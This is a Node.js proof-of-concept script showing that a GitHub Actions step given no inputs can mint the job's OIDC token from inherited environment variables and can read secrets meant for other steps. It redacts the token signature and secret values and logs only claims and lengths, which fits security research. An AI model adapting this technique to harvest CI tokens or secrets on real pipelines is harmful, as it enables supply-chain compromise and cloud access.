// PROOF OBJECTIVE: a step that the workflow author passed nothing to can mint
// the job's OIDC token purely from job-scoped environment it inherits.
// The token is NOT printed. Only its decoded claims are, and the signature is
// discarded, so nothing usable leaves the run log.
const https = require('https');
const url = process.env.ACTIONS_ID_TOKEN_REQUEST_URL;
const tok = process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN;
console.log('ACTIONS_ID_TOKEN_REQUEST_URL   present:', !!url);
console.log('ACTIONS_ID_TOKEN_REQUEST_TOKEN present:', !!tok);
if (!url || !tok) { console.log('RESULT: NOT_RETRIEVABLE - the request vars are absent'); process.exit(0); }
const u = new URL(url + '&audience=stillos-coresidency-poc');
https.get({ hostname: u.hostname, path: u.pathname + u.search, headers: { Authorization: `Bearer ${tok}`, Accept: 'application/json' } }, (res) => {
  let b = '';
  res.on('data', (d) => { b += d; });
  res.on('end', () => {
    console.log('token endpoint HTTP', res.statusCode);
    let jwt;
    try { jwt = JSON.parse(b).value; } catch (e) { console.log('RESULT: NOT_RETRIEVABLE - unparseable response'); return; }
    if (!jwt) { console.log('RESULT: NOT_RETRIEVABLE - no value in response'); return; }
    const parts = jwt.split('.');
    const claims = JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8'));
    console.log('RESULT: RETRIEVED - a real signed OIDC token was minted by a step given nothing');
    console.log('jwt parts:', parts.length, ' signature discarded, length was', parts[2].length);
    ['iss', 'aud', 'sub', 'repository', 'repository_owner', 'workflow', 'job_workflow_ref', 'ref', 'actor', 'event_name'].forEach((k) => console.log('  claim', k, '=', claims[k]));
    console.log('  exp - iat (seconds):', claims.exp - claims.iat);
    // Second half of the proof: the same step also reads named secrets the
    // caller placed in the job environment for a DIFFERENT step.
    const names = Object.keys(process.env).filter((k) => /^POC_/.test(k));
    console.log('job env vars this step was never given:', names.join(', ') || 'none');
    names.forEach((n) => console.log('  ', n, 'length', String(process.env[n]).length, 'value redacted'));
  });
}).on('error', (e) => console.log('RESULT: NOT_RETRIEVABLE -', e.message));
